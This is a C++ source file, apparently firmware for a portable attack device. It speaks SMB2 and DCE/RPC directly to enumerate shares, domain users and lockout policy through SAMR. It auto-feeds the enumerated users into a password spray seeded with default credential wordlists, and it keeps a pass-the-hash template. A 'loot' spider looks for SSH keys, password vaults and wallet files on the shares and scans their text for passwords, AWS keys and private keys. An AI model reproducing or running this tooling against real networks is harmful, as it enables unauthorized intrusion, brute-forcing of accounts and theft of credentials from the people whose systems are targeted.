        return true;
    }

    // Create-or-overwrite a file for writing (V1 smbSerialWrite upload). GENERIC_WRITE +
    // FILE_OVERWRITE_IF so the remote file is created if absent or truncated if present.
    bool createWrite(const String& name, uint8_t fileId[16]){
        std::vector<uint8_t> u; smbAsciiToU16(name.c_str(),u);
        std::vector<uint8_t> b; smbPut16(b,57); b.push_back(0); b.push_back(0);
        smbPut32(b,2);                               // ImpersonationLevel
        smbPut64(b,0); smbPut64(b,0);
        smbPut32(b, 0x40000000u | 0x00000002u);      // GENERIC_WRITE | FILE_WRITE_DATA
        smbPut32(b,0);                               // FileAttributes
        smbPut32(b,7);                               // ShareAccess R/W/D
        smbPut32(b,5);                               // CreateDisposition FILE_OVERWRITE_IF
        smbPut32(b,0x40);                            // CreateOptions FILE_NON_DIRECTORY_FILE
        smbPut16(b,0x78); smbPut16(b,u.size());
        smbPut32(b,0); smbPut32(b,0);
        for(auto c:u) b.push_back(c);
        if(u.empty()) b.push_back(0);
        if(!send(SMB2_CREATE,b)){ lastError="createW send"; return false; }
        std::vector<uint8_t> rx; uint32_t st=recv(rx);
        if(st!=NT_SUCCESS){ lastError="createW "+name+" st "+String(st,HEX); return false; }
        if(rx.size()<64+80){ lastError="createW resp short"; return false; }
        memcpy(fileId,&rx[64+64],16);
        return true;
    }
    // SMB2 WRITE (mirror of readChunk). Returns bytes written, -1 on error. DataOffset =
    // SMB2 header(64) + WRITE fixed(48) = 0x70.
    int writeChunk(const uint8_t fid[16], uint64_t offset, const uint8_t* src, uint32_t len){
        std::vector<uint8_t> b;
        smbPut16(b,49);                              // StructureSize
        smbPut16(b,0x70);                            // DataOffset
        smbPut32(b,len);                             // Length
        smbPut64(b,offset);                          // Offset
        for(int i=0;i<16;i++) b.push_back(fid[i]);   // FileId
        smbPut32(b,0);                               // Channel
        smbPut32(b,0);                               // RemainingBytes
        smbPut16(b,0); smbPut16(b,0);                // WriteChannelInfo Offset/Length
        smbPut32(b,0);                               // Flags
        for(uint32_t i=0;i<len;i++) b.push_back(src[i]);
        if(!send(SMB2_WRITE,b)){ lastError="write send"; return -1; }
        std::vector<uint8_t> rx; uint32_t st=recv(rx,8000);
        if(st!=NT_SUCCESS){ lastError="write st "+String(st,HEX); return -1; }
        if(rx.size()>=64+8) return (int)smbGet32(&rx[64+4]);   // WRITE response Count
        return (int)len;
    }

    // ---- generic DCE/RPC over a named pipe (samr/lsarpc/...), V1 verbatim ----
    bool rpcOpenPipe(const char* name, uint8_t fidOut[16]){
        return create(name,false,fidOut,nullptr,0x0012019F);
    }
    bool rpcPipeWrite(const uint8_t fid[16], const std::vector<uint8_t>& data){
        std::vector<uint8_t> b; smbPut16(b,49); smbPut16(b,0x70); smbPut32(b,data.size());
        smbPut64(b,0); for(int i=0;i<16;i++) b.push_back(fid[i]);
        smbPut32(b,0); smbPut32(b,0); smbPut16(b,0); smbPut16(b,0); smbPut32(b,0);
        for(auto c:data) b.push_back(c);
        if(!send(SMB2_WRITE,b)){ lastError="rpcWr send"; return false; }
        std::vector<uint8_t> rx; uint32_t st=recv(rx);
        if(st!=NT_SUCCESS){ lastError="rpcWr st "+String(st,HEX); return false; }
        return true;
    }
    bool rpcPipeRead(const uint8_t fid[16], std::vector<uint8_t>& out){
        std::vector<uint8_t> buf(16384);
        int n=readChunk(fid,0,16384,buf.data());
        if(n<0){ lastError="rpcRd io"; return false; }
        out.assign(buf.begin(),buf.begin()+n); return true;
    }
    bool rpcBind(const uint8_t fid[16], const uint8_t uuid[16], uint16_t vmaj, uint16_t vmin){
        std::vector<uint8_t> bind;
        bind.push_back(5);bind.push_back(0);bind.push_back(11);bind.push_back(3);
        smbPut32(bind,0x00000010);
        smbPut16(bind,0); smbPut16(bind,0);
        smbPut32(bind,1);
        smbPut16(bind,4280); smbPut16(bind,4280);
        smbPut32(bind,0);
        bind.push_back(1);bind.push_back(0);bind.push_back(0);bind.push_back(0);
        smbPut16(bind,0); bind.push_back(1); bind.push_back(0);
        for(int i=0;i<16;i++) bind.push_back(uuid[i]); smbPut16(bind,vmaj); smbPut16(bind,vmin);
        { const uint8_t n[16]={0x04,0x5d,0x88,0x8a,0xeb,0x1c,0xc9,0x11,0x9f,0xe8,0x08,0x00,0x2b,0x10,0x48,0x60};
          for(int i=0;i<16;i++) bind.push_back(n[i]); smbPut32(bind,2); }
        bind[8]=bind.size()&0xff; bind[9]=(bind.size()>>8)&0xff;
        if(!rpcPipeWrite(fid,bind)) return false;
        std::vector<uint8_t> brx; if(!rpcPipeRead(fid,brx)) return false;
        if(brx.size()<4 || brx[2]!=12){ lastError="bind nak"; return false; }
        return true;
    }
    uint32_t rpcCall(const uint8_t fid[16], uint16_t opnum, const std::vector<uint8_t>& stub,
                     std::vector<uint8_t>& out, uint32_t callId=2){
        std::vector<uint8_t> req;
        req.push_back(5);req.push_back(0);req.push_back(0);req.push_back(3);
        smbPut32(req,0x00000010);
        smbPut16(req,0); smbPut16(req,0);
        smbPut32(req,callId);
        smbPut32(req,(uint32_t)stub.size());
        smbPut16(req,0);
        smbPut16(req,opnum);
        for(auto c:stub) req.push_back(c);
        req[8]=req.size()&0xff; req[9]=(req.size()>>8)&0xff;
        if(!rpcPipeWrite(fid,req)) return 0xFFFFFFFF;
        std::vector<uint8_t> rx; if(!rpcPipeRead(fid,rx)) return 0xFFFFFFFF;
        if(rx.size()<24){ lastError="rpc resp short"; return 0xFFFFFFFF; }
        uint8_t ptype=rx[2];
        out.assign(rx.begin()+24, rx.end());
        if(ptype==3){ uint32_t fc=out.size()>=4?smbGet32(&out[0]):0; lastError="rpc fault "+String(fc,HEX); return 0xFFFFFFFF; }
        return NT_SUCCESS;
    }
};

// srvsvc NetrShareEnum over IPC$ (V1 verbatim)
static bool smbEnumShares(Smb2& s, std::vector<String>& shares){
    uint32_t savedTree=s.treeId;
    if(!s.treeConnect("IPC$")) return false;
    uint8_t fid[16];
    if(!s.create("srvsvc",false,fid,nullptr,0x0012019F)){ s.treeDisconnect(); return false; }
    auto rpcWrite=[&](const std::vector<uint8_t>& data)->bool{
        std::vector<uint8_t> b; smbPut16(b,49); smbPut16(b,0x70); smbPut32(b,data.size());
        smbPut64(b,0); for(int i=0;i<16;i++) b.push_back(fid[i]);
        smbPut32(b,0); smbPut32(b,0); smbPut16(b,0); smbPut16(b,0); smbPut32(b,0);
        for(auto c:data) b.push_back(c);
        if(!s.send(SMB2_WRITE,b)){ s.lastError="rpcWr send"; return false; }
        std::vector<uint8_t> rx; uint32_t st=s.recv(rx);
        if(st!=NT_SUCCESS){ s.lastError="rpcWr st "+String(st,HEX); return false; }
        return true;
    };
    std::vector<uint8_t> rpcBuf(8192);
    auto rpcRead=[&](std::vector<uint8_t>& out)->bool{
        int n=s.readChunk(fid,0,8192,rpcBuf.data());
        if(n<0){ s.lastError="rpcRd io"; return false; }
        out.assign(rpcBuf.begin(),rpcBuf.begin()+n); return true;
    };
    std::vector<uint8_t> bind;
    bind.push_back(5);bind.push_back(0);bind.push_back(11);bind.push_back(3);
    smbPut32(bind,0x00000010);
    smbPut16(bind,0); smbPut16(bind,0);
    smbPut32(bind,1);
    smbPut16(bind,4280); smbPut16(bind,4280);
    smbPut32(bind,0);
    bind.push_back(1);bind.push_back(0);bind.push_back(0);bind.push_back(0);
    smbPut16(bind,0); bind.push_back(1); bind.push_back(0);
    { const uint8_t u[16]={0xc8,0x4f,0x32,0x4b,0x70,0x16,0xd3,0x01,0x12,0x78,0x5a,0x47,0xbf,0x6e,0xe1,0x88};
      for(int i=0;i<16;i++) bind.push_back(u[i]); smbPut16(bind,3); smbPut16(bind,0); }
    { const uint8_t u[16]={0x04,0x5d,0x88,0x8a,0xeb,0x1c,0xc9,0x11,0x9f,0xe8,0x08,0x00,0x2b,0x10,0x48,0x60};
      for(int i=0;i<16;i++) bind.push_back(u[i]); smbPut32(bind,2); }
    bind[8]=bind.size()&0xff; bind[9]=(bind.size()>>8)&0xff;
    std::vector<uint8_t> brx;
    if(!rpcWrite(bind)){ s.lastError="bind "+s.lastError; s.closeFid(fid); s.treeDisconnect(); return false; }
    if(!rpcRead(brx)){ s.lastError="bindack "+s.lastError; s.closeFid(fid); s.treeDisconnect(); return false; }
    std::vector<uint8_t> req;
    req.push_back(5);req.push_back(0);req.push_back(0);req.push_back(3);
    smbPut32(req,0x00000010);
    smbPut16(req,0); smbPut16(req,0);
    smbPut32(req,2);
    smbPut32(req,0);
    smbPut16(req,0);
    smbPut16(req,15);
    String srv="\\\\"+s.host.toString();
    std::vector<uint8_t> su; smbAsciiToU16(srv.c_str(),su); su.push_back(0); su.push_back(0);
    uint32_t chars=su.size()/2;
    smbPut32(req,0x00020000);
    smbPut32(req,chars); smbPut32(req,0); smbPut32(req,chars);
    for(auto c:su) req.push_back(c);
    while(req.size()%4) req.push_back(0);
    smbPut32(req,1);
    smbPut32(req,1);
    smbPut32(req,0x00020004);
    smbPut32(req,0);
    smbPut32(req,0);
    smbPut32(req,0xFFFFFFFF);
    smbPut32(req,0x00020008);
    smbPut32(req,0);
    req[8]=req.size()&0xff; req[9]=(req.size()>>8)&0xff;
    uint32_t allocHint=req.size()-24; req[16]=allocHint&0xff; req[17]=(allocHint>>8)&0xff;
    std::vector<uint8_t> rx;
    bool okW=rpcWrite(req); bool okR=okW&&rpcRead(rx);
    s.closeFid(fid); s.treeDisconnect(); s.treeId=savedTree;
    if(!okW){ s.lastError="enumReq "+s.lastError; return false; }
    if(!okR){ s.lastError="enumRd "+s.lastError; return false; }
    if(rx.size()<40){ s.lastError="enumRd short "+String((int)rx.size()); return false; }
    size_t c=24;
    auto rd32=[&](size_t& p)->uint32_t{ if(p+4>rx.size()) return 0; uint32_t v=smbGet32(&rx[p]); p+=4; return v; };
    rd32(c); rd32(c); rd32(c);
    uint32_t entries=rd32(c);
    rd32(c);
    uint32_t maxc=rd32(c);
    if(entries>256) entries=256; if(maxc<entries) entries=maxc;
    std::vector<uint32_t> types(entries);
    for(uint32_t i=0;i<entries;i++){ rd32(c); types[i]=rd32(c); rd32(c); }
    for(uint32_t i=0;i<entries;i++){
        uint32_t mx=rd32(c); uint32_t ofs=rd32(c); uint32_t ac=rd32(c); (void)mx;(void)ofs;
        if(c+ac*2>rx.size()) break;
        String nm=smbU16ToAscii(&rx[c], (ac>0?(int)ac-1:0)*2);
        c+=ac*2; while(c%4) c++;
        uint32_t mx2=rd32(c); uint32_t ofs2=rd32(c); uint32_t ac2=rd32(c); (void)mx2;(void)ofs2;
        c+=ac2*2; while(c%4) c++;
        if(nm.length()){ shares.push_back(nm); }
    }
    return true;
}

// =================== SAMR enumeration (enum4linux-style), V1 verbatim =========
struct SamrResults {
    bool ok=false;
    String domainName, domainSid;
    int  minPwdLen=-1, pwdHistory=-1; uint32_t pwdProps=0;
    long maxPwdAgeDays=-1;
    int  lockoutThreshold=-1; long lockoutWindowMin=-1, lockoutDurMin=-1;
    std::vector<std::pair<uint32_t,String>> users;
};
static void smbParseEnumBuffer(const std::vector<uint8_t>& o, std::vector<std::pair<uint32_t,String>>& out){
    size_t p=0;
    auto r16=[&]()->uint16_t{ if(p+2>o.size())return 0; uint16_t v=smbGet16(&o[p]); p+=2; return v; };
    auto r32=[&]()->uint32_t{ if(p+4>o.size())return 0; uint32_t v=smbGet32(&o[p]); p+=4; return v; };
    r32();
    uint32_t bufref=r32(); if(!bufref) return;
    uint32_t entries=r32(); r32();
    uint32_t maxc=r32();
    if(entries>maxc) entries=maxc; if(entries>512) entries=512;
    struct E{ uint32_t rid; uint32_t nameRef; uint16_t len; };
    std::vector<E> es(entries);
    for(uint32_t i=0;i<entries;i++){ E e; e.rid=r32(); e.len=r16(); r16(); e.nameRef=r32(); es[i]=e; }
    for(uint32_t i=0;i<entries;i++){
        if(!es[i].nameRef) continue;
        r32(); r32(); uint32_t ac=r32();
        if(p+(size_t)ac*2>o.size()) break;
        String nm=smbU16ToAscii(&o[p], (int)ac*2);
        p+=(size_t)ac*2; while(p%4) p++;
        out.push_back(std::make_pair(es[i].rid, nm));
    }
}
static bool smbSamrEnum(Smb2& s, SamrResults& R, bool verbose){
    static const uint8_t SAMR_UUID[16]={0x78,0x57,0x34,0x12,0x34,0x12,0xcd,0xab,0xef,0x00,0x01,0x23,0x45,0x67,0x89,0xac};
    uint32_t savedTree=s.treeId;
    if(!s.treeConnect("IPC$")){ s.lastError="samr tc "+s.lastError; return false; }
    uint8_t fid[16];
    if(!s.rpcOpenPipe("samr",fid)){ s.lastError="samr open "+s.lastError; s.treeDisconnect(); s.treeId=savedTree; return false; }
    auto cleanup=[&](){ s.closeFid(fid); s.treeDisconnect(); s.treeId=savedTree; };
    if(!s.rpcBind(fid,SAMR_UUID,1,0)){ s.lastError="samr bind "+s.lastError; cleanup(); return false; }
    (void)verbose;
    uint32_t cid=2;
    std::vector<uint8_t> out;
    { std::vector<uint8_t> st;
      smbPut32(st,0x00020000); smbPut16(st,0x005c); smbPut16(st,0);
      smbPut32(st,0x02000000);
      if(s.rpcCall(fid,0,st,out,cid++)!=NT_SUCCESS){ s.lastError="SamrConnect "+s.lastError; cleanup(); return false; }
      if(out.size()<24){ s.lastError="connect short"; cleanup(); return false; }
    }
    uint8_t srvH[20]; memcpy(srvH,out.data(),20);
    std::vector<std::pair<uint32_t,String>> doms;
    { std::vector<uint8_t> st; for(int i=0;i<20;i++) st.push_back(srvH[i]);
      smbPut32(st,0); smbPut32(st,0xffffffff);
      if(s.rpcCall(fid,6,st,out,cid++)!=NT_SUCCESS){ s.lastError="SamrEnumDomains "+s.lastError; cleanup(); return false; }
      smbParseEnumBuffer(out,doms);
    }
    for(auto& d:doms){ if(!d.second.equalsIgnoreCase("Builtin")){ R.domainName=d.second; break; } }
    if(R.domainName.length()==0 && doms.size()) R.domainName=doms[0].second;
    std::vector<uint8_t> sidBody; uint8_t subCount=0;
    { std::vector<uint8_t> st; for(int i=0;i<20;i++) st.push_back(srvH[i]);
      std::vector<uint8_t> nu; smbAsciiToU16(R.domainName.c_str(),nu); uint32_t nc=nu.size()/2;
      smbPut16(st,nc*2); smbPut16(st,nc*2); smbPut32(st,0x00020000);
      smbPut32(st,nc); smbPut32(st,0); smbPut32(st,nc);
      for(auto c:nu) st.push_back(c);
      if(s.rpcCall(fid,5,st,out,cid++)!=NT_SUCCESS){ s.lastError="SamrLookupDomain "+s.lastError; cleanup(); return false; }
      size_t p=0; auto r32=[&]()->uint32_t{ if(p+4>out.size())return 0; uint32_t v=smbGet32(&out[p]); p+=4; return v; };
      uint32_t sidref=r32();
      if(sidref){
          uint32_t mc=r32(); (void)mc;
          if(p+2<=out.size()){ uint8_t rev=out[p]; subCount=out[p+1]; p+=2;
              R.domainSid="S-"+String(rev);
              if(p+6<=out.size()){ uint64_t ia=0; for(int i=0;i<6;i++) ia=(ia<<8)|out[p+i]; p+=6; R.domainSid+="-"+String((unsigned long)ia);
                  sidBody.push_back(rev); sidBody.push_back(subCount); for(int i=0;i<6;i++) sidBody.push_back(out[p-6+i]);
                  for(int k=0;k<subCount;k++){ uint32_t sa=r32(); R.domainSid+="-"+String((unsigned long)sa);
                      sidBody.push_back(sa&0xff); sidBody.push_back((sa>>8)&0xff); sidBody.push_back((sa>>16)&0xff); sidBody.push_back((sa>>24)&0xff); }
              }
          }
      }
      if(sidBody.empty()){ s.lastError="no domain SID"; cleanup(); return false; }
    }
    uint8_t domH[20];
    { std::vector<uint8_t> st; for(int i=0;i<20;i++) st.push_back(srvH[i]);
      smbPut32(st,0x02000000);
      smbPut32(st,subCount);
      for(auto c:sidBody) st.push_back(c);
      if(s.rpcCall(fid,7,st,out,cid++)!=NT_SUCCESS){ s.lastError="SamrOpenDomain "+s.lastError; cleanup(); return false; }
      if(out.size()<24){ s.lastError="opendom short"; cleanup(); return false; }
      memcpy(domH,out.data(),20);
    }
    { std::vector<uint8_t> st; for(int i=0;i<20;i++) st.push_back(domH[i]); smbPut16(st,1);
      if(s.rpcCall(fid,8,st,out,cid++)==NT_SUCCESS){
          size_t p=0; auto r32=[&]()->uint32_t{ if(p+4>out.size())return 0; uint32_t v=smbGet32(&out[p]); p+=4; return v; };
          uint32_t ref=r32();
          if(ref && p+4<=out.size()){ p+=2; p+=2;
              if(p+24<=out.size()){ R.minPwdLen=smbGet16(&out[p]); R.pwdHistory=smbGet16(&out[p+2]); R.pwdProps=smbGet32(&out[p+4]);
                  int64_t maxAge=(int64_t)smbGet64(&out[p+8]);
                  if(maxAge!=0 && maxAge!=(int64_t)0x8000000000000000LL) R.maxPwdAgeDays=(long)((-maxAge)/(10000000LL*86400LL)); }
          }
      }
    }
    { std::vector<uint8_t> st; for(int i=0;i<20;i++) st.push_back(domH[i]); smbPut16(st,12);
      if(s.rpcCall(fid,8,st,out,cid++)==NT_SUCCESS){
          size_t p=0; auto r32=[&]()->uint32_t{ if(p+4>out.size())return 0; uint32_t v=smbGet32(&out[p]); p+=4; return v; };
          uint32_t ref=r32();
          if(ref){ p+=2; while(p%8) p++;
              if(p+18<=out.size()){ int64_t dur=(int64_t)smbGet64(&out[p]); int64_t win=(int64_t)smbGet64(&out[p+8]);
                  R.lockoutThreshold=smbGet16(&out[p+16]);
                  if(dur) R.lockoutDurMin=(long)((-dur)/(10000000LL*60LL));
                  if(win) R.lockoutWindowMin=(long)((-win)/(10000000LL*60LL)); }
          }
      }
    }
    { std::vector<uint8_t> st; for(int i=0;i<20;i++) st.push_back(domH[i]);
      smbPut32(st,0); smbPut32(st,0); smbPut32(st,0xffffffff);
      if(s.rpcCall(fid,13,st,out,cid++)==NT_SUCCESS){ smbParseEnumBuffer(out,R.users); }
    }
    { std::vector<uint8_t> st; for(int i=0;i<20;i++) st.push_back(domH[i]); s.rpcCall(fid,1,st,out,cid++); }
    { std::vector<uint8_t> st; for(int i=0;i<20;i++) st.push_back(srvH[i]); s.rpcCall(fid,1,st,out,cid++); }
    cleanup();
    R.ok=true;
    return true;
}

// quick recon: one negotiate + NTLM Type1->Type2 round to read the computer name.
static String smbIdentify(IPAddress ip){
    Smb2 s; String name="";
    if(s.connect(ip) && s.negotiate()){
        std::vector<uint8_t> t1; s.ntlmType1(t1);
        std::vector<uint8_t> b; smbPut16(b,25); b.push_back(0); b.push_back(1);
        smbPut32(b,0); smbPut32(b,0); smbPut16(b,0x58); smbPut16(b,t1.size());
        smbPut64(b,0); for(auto c:t1) b.push_back(c);
        if(s.send(SMB2_SESSION_SETUP,b)){
            std::vector<uint8_t> rx; uint32_t st=s.recv(rx);
            if(st==NT_MORE_PROCESSING && rx.size()>=64+8){
                uint16_t sbOff=smbGet16(&rx[64+4]); uint16_t sbLen=smbGet16(&rx[64+6]);
                if((uint32_t)sbOff+sbLen<=rx.size()){
                    uint8_t ch[8]; std::vector<uint8_t> ti;
                    s.ntlmType2(&rx[sbOff],sbLen,ch,ti); s.parseTargetInfo(ti);
                    name=s.targetName;
                }
            }
        }
    }
    s.close(); return name;
}

// ---- report helpers (V1 smbWriteReport + the small formatters) ----
static String smbSafeName(const String& in){
    String o; for(size_t i=0;i<in.length();i++){ char c=in[i]; o += (isalnum((int)c)||c=='-'||c=='_')?c:'_'; }
    if(o.length()==0) o="share"; return o;
}
static String smbDialectStr(uint16_t d){
    switch(d){ case 0x202:return "2.0.2"; case 0x210:return "2.1"; case 0x300:return "3.0"; case 0x302:return "3.0.2"; default:return "0x"+String(d,HEX); }
}
static String smbIdentityStr(Smb2& s){ return s.authUser.length()? s.authUser : (s.authMode_guest?"guest":"anonymous"); }
static String smbBadge(Smb2& s){ return s.authUser.length()?("["+s.authUser+"]"):(s.authMode_guest?"[guest]":"[anon]"); }

static void smbLog(const String& line);   // fwd: defined with the V1 feature ports below

// one-file recon report: identity + per-share access matrix (R/W) for the current
// identity. W probe creates+deletes a temp file. Returns the SD path, "" on fail.
static String smbWriteReport(Smb2& s, const std::vector<String>& shares,
                             std::function<void(int,int)> onProg=nullptr){
    String path="/evil/smb/report_"+smbSafeName(s.host.toString())+".txt";
    fs::File f=storage().open(path.c_str(),"w",true); if(!f){ s.lastError="report open fail"; return ""; }
    f.println("=== SMB Explorer report ===");
    f.print("host      : "); f.println(s.host.toString());
    f.print("name      : "); f.println(s.targetName.length()?s.targetName:String("(unknown)"));
    f.print("domain    : "); f.println(s.targetDomain.length()?s.targetDomain:String("(unknown)"));
    f.print("dialect   : SMB "); f.println(smbDialectStr(s.dialect));
    f.print("signing   : "); f.println(s.signingRequired?"required":"optional");
    f.print("identity  : "); f.println(smbIdentityStr(s));
    f.print("shares    : "); f.println(String((int)shares.size()));
    f.println();
    f.println("access matrix (current identity):");
    f.println("  R = readable   W = writable   - = denied");
    int rN=0,wN=0;
    for(size_t i=0;i<shares.size();i++){
        if(onProg) onProg((int)i+1,(int)shares.size());
        char rc='-', wc='-';
        if(s.treeConnect(shares[i])){ rc='R'; rN++; if(s.testWrite("")){ wc='W'; wN++; } s.treeDisconnect(); }
        char line[96]; snprintf(line,sizeof line,"  [%c%c]  %s", rc, wc, shares[i].c_str()); f.println(line);
    }
    f.print("\nreadable: "); f.print(rN); f.print("   writable: "); f.println(wN);
    f.println("(loot: see loot_<share>.txt after a spider)");
    f.close();
    smbLog("REPORT "+s.host.toString()+" -> "+path+" (R="+String(rN)+" W="+String(wN)+")");
    return path;
}

// ---------- V1 feature ports (session log, feed, spray, spider, mirror) ----------
#define SMB_SESSION_LOG "/evil/smb/session.log"
#define SMB_USERS_FILE  "/evil/smb/smb_users.txt"
#define SMB_PASS_FILE   "/evil/smb/smb_pass.txt"
#define SMB_CREDS_FILE  "/evil/smb/smb_creds.txt"
#define SMB_HITS_FILE   "/evil/smb/smb_hits.txt"
#define SMB_HASHES_FILE "/evil/smb/smb_hashes.txt"
#define SMB_SPRAY_MAXTRIES 1000

// File-copy buffer (download + mirror), allocated only for the duration of a copy. It used to be a
// static 8K array in this header, i.e. 8K of permanent RAM, twice (header included by registry.cpp
// AND kernel.cpp). Tries 8K like V1, falls back to 4K/2K under heap pressure. Caller frees.
static inline uint8_t* smbIoAlloc(uint32_t& n) {
  for (n = 8192; n >= 2048; n /= 2) { uint8_t* b = (uint8_t*)malloc(n); if (b) return b; }
  n = 0; return nullptr;
}

static String smbHuman(uint64_t b){
    char o[20];
    if(b<1024ULL) snprintf(o,sizeof o,"%uB",(unsigned)b);
    else if(b<1024ULL*1024) snprintf(o,sizeof o,"%.1fK",(double)b/1024.0);
    else if(b<1024ULL*1024*1024) snprintf(o,sizeof o,"%.1fM",(double)b/1048576.0);
    else snprintf(o,sizeof o,"%.1fG",(double)b/1073741824.0);
    return String(o);
}
// append one timestamped line to the SD session log (V1 smbLog)
static void smbLog(const String& line){
    fs::File f=storage().open(SMB_SESSION_LOG,"a",true);
    if(!f) return;
    f.printf("[%lu] %s\n",(unsigned long)millis(),line.c_str());
    f.close();
}
// write enumerated accounts to smb_users.txt (skip machine accounts ending '$'),
// so the spray targets real users. Returns count written (V1 smbFeedUsersFromEnum).
static int smbFeedUsersFromEnum(const std::vector<std::pair<uint32_t,String>>& users){
    fs::File f=storage().open(SMB_USERS_FILE,"w",true);
    if(!f) return 0;
    f.println("# users enumerated via SAMR (smb_enum) - auto-fed for targeted spray");
    int n=0;
    for(auto& u:users){ if(u.second.length()==0) continue; if(u.second.endsWith("$")) continue; f.println(u.second); n++; }
    f.close();
    return n;
}
// create a commented creds template the first time (V1 smbEnsureCredsTemplate)
static void smbEnsureCredsTemplate(){
    if(storage().exists(SMB_CREDS_FILE)) return;
    fs::File f=storage().open(SMB_CREDS_FILE,"w",true);
    if(!f) return;
    f.println("# Auto SMB credentials wordlist");
    f.println("# one entry per line, format  user:password");
    f.println("# '#' starts a comment; 'user' alone means empty password");
    f.println("# domain accounts: DOMAIN\\user:password");
    f.println("# examples (uncomment / edit):");
    f.println("#admin:admin");
    f.println("#admin:password");
    f.println("#root:toor");
    f.close();
}
// V1 smbSeedWordlists: seed 25 common users x 40 passwords into smb_users.txt/smb_pass.txt so
// the creds spray has something to try out-of-the-box. Returns the combo count; sets wroteU/P.
static int smbSeedWordlists(bool force, bool& wroteU, bool& wroteP){
    wroteU = wroteP = false;
    static const char* users[]={
        "administrator","admin","guest","user","root","test","backup","nas","qnap","synology",
        "pi","oracle","sa","ftp","www","web","service","operator","manager","supervisor",
        "support","info","scanner","print","smbuser", 0 };
    static const char* pass[]={
        "password","admin","123456","12345678","123456789","admin123","password1","Password1",
        "root","toor","qwerty","letmein","welcome","changeme","P@ssw0rd","nas","1234","test",
        "guest","raspberry","synology","qnapadmin","12345","1234567890","abc123","admin@123",
        "Admin123","Welcome1","Welcome123","P@ssword1","Passw0rd","Summer2024","Winter2024",
        "Autumn2024","Spring2024","Summer2025","Password123","Qwerty123","iloveyou","000000", 0 };
    if(force || !storage().exists(SMB_USERS_FILE)){
        fs::File f=storage().open(SMB_USERS_FILE,"w",true);
        if(f){ f.println("# common SMB usernames (SecLists-derived) - one per line, # = comment");
               for(int i=0;users[i];i++) f.println(users[i]); f.close(); wroteU=true; }
    }
    if(force || !storage().exists(SMB_PASS_FILE)){
        fs::File f=storage().open(SMB_PASS_FILE,"w",true);
        if(f){ f.println("# common SMB passwords (SecLists-derived) - one per line, # = comment");
               for(int i=0;pass[i];i++) f.println(pass[i]); f.close(); wroteP=true; }
    }
    int nu=0,np=0; for(int i=0;users[i];i++) nu++; for(int i=0;pass[i];i++) np++;
    return nu*np;
}
// create the NT-hash capture template the first time (V1 smbEnsureHashesTemplate)
static void smbEnsureHashesTemplate(){
    if(storage().exists(SMB_HASHES_FILE)) return;
    fs::File f=storage().open(SMB_HASHES_FILE,"w",true);
    if(!f) return;
    f.println("# SMB NT-hash capture for pass-the-hash");
    f.println("# paste captured hashes here, one per line. Two formats accepted:");
    f.println("#   user:nthash                 (nthash = 32 hex)");
    f.println("#   DOMAIN\\user:rid:lm:nt:::    (pwdump / secretsdump output)");
    f.println("# '#' = comment. Example (empty-password NT hash):");
    f.println("#administrator:31d6cfe0d16ae931b73c59d7e0c089c0");
    f.close();
}
// parse one hash line -> user + 32-hex nthash (V1 smbParseHashLine)
static bool smbParseHashLine(const String& line, String& user, String& nthash){
    String l=line; l.trim();
    if(l.length()==0 || l[0]=='#') return false;
    std::vector<String> f; int st=0;
    for(int i=0;i<=(int)l.length();i++){ if(i==(int)l.length()||l[i]==':'){ f.push_back(l.substring(st,i)); st=i+1; } }
    if(f.size()>=4 && f[3].length()==32){ user=f[0]; nthash=f[3]; return true; }   // pwdump
    if(f.size()>=2 && f[1].length()==32){ user=f[0]; nthash=f[1]; return true; }   // user:nthash
    return false;
}

// loot/spider helpers (V1 verbatim)
static bool smbLootMatch(const String& nameLower){
    static const char* pats[]={"id_rsa","id_dsa","id_ecdsa","id_ed25519",".kdbx",".kdb",".ppk",
        ".pem",".key",".pfx",".p12",".env","password","passwd","secret",".bak","backup","shadow",
        ".ovpn",".sql","web.config",".config","credential","wallet.dat",".rdp",".vnc",".keychain",
        "unattend.xml","sysprep",".pgpass",".netrc","known_hosts",0};
    for(int i=0;pats[i];i++) if(nameLower.indexOf(pats[i])>=0) return true;
    return false;
}
// V1 smbLootTexty: a loot match whose extension is text-like, worth peeking for secrets.
static bool smbLootTexty(const String& nameLower){
    static const char* ext[]={".env",".ini",".conf",".cnf",".cfg",".config",".yml",".yaml",
        ".json",".xml",".ovpn",".txt",".ps1",".sh",".bat",".cmd",".properties",".pgpass",".netrc",0};
    for(int i=0;ext[i];i++) if(nameLower.endsWith(ext[i])) return true;
    return false;
}
// V1 smbLootPeek: read up to 8KB of a texty loot file and append any secret-bearing lines
// (<= 8 hits) to loot_<share>.txt. On-demand 8KB buffer, freed after; best-effort on low heap.
static void smbLootPeek(Smb2& s, const String& fullPath, uint64_t size, fs::File& lf){
    if(!lf || size==0) return;
    uint8_t fid[16]; uint64_t fsz=0;
    if(!s.create(fullPath,false,fid,&fsz)) return;
    const uint32_t PKCAP=8192;
    uint8_t* pk=(uint8_t*)malloc(PKCAP);
    if(!pk){ s.closeFid(fid); return; }
    uint32_t cap=(uint32_t)(size<PKCAP-1?size:PKCAP-1);
    uint32_t got=0;
    while(got<cap){ int n=s.readChunk(fid,got,(cap-got<4096?cap-got:4096),pk+got); if(n<=0) break; got+=n; }
    s.closeFid(fid); pk[got]=0;
    static const char* pats[]={"password","passwd","pwd=","pwd:","secret","api_key","apikey",
        "access_key","aws_secret","akia","begin rsa private","begin openssh private","begin private",
        "token=","token:","client_secret","connectionstring","bearer ",0};
    int hits=0; uint32_t ls=0; char line[160];
    for(uint32_t i=0;i<=got && hits<8;i++){
        if(i==got || pk[i]=='\n' || pk[i]=='\r'){
            uint32_t n=0;
            for(uint32_t k=ls;k<i && n<150;k++){ char c=(char)pk[k]; line[n++]=(c>=32&&c<127)?c:'.'; }
            line[n]=0;
            if(n>0){ String low(line); low.toLowerCase();
                for(int p=0;pats[p];p++){ if(low.indexOf(pats[p])>=0){ lf.printf("    > %s\n", line); hits++; break; } } }
            ls=i+1;
        }
    }
    free(pk);
}
static const char* SPIDER_EXTS[]={
    ".txt",".pdf",".doc",".docx",".xls",".xlsx",".csv",".conf",".ini",".cfg",
    ".env",".yml",".yaml",".json",".xml",".key",".pem",".ppk",".pfx",".p12",
    ".kdbx",".ovpn",".sql",".bak",".zip",".tar",".gz",".sh",".ps1",".bat",0};
static int smbSpiderExtCount(){ int n=0; while(SPIDER_EXTS[n]) n++; return n; }
static bool smbSpiderKeep(const String& nameLower, const std::vector<uint8_t>* filterOn){
    if(!filterOn) return true;
    int N=smbSpiderExtCount();
    if((int)filterOn->size()<N+1) return true;
    bool allOn=true; for(int i=0;i<N+1;i++) if(!(*filterOn)[i]){ allOn=false; break; }
    if(allOn) return true;                                   // ALL selected => no filter
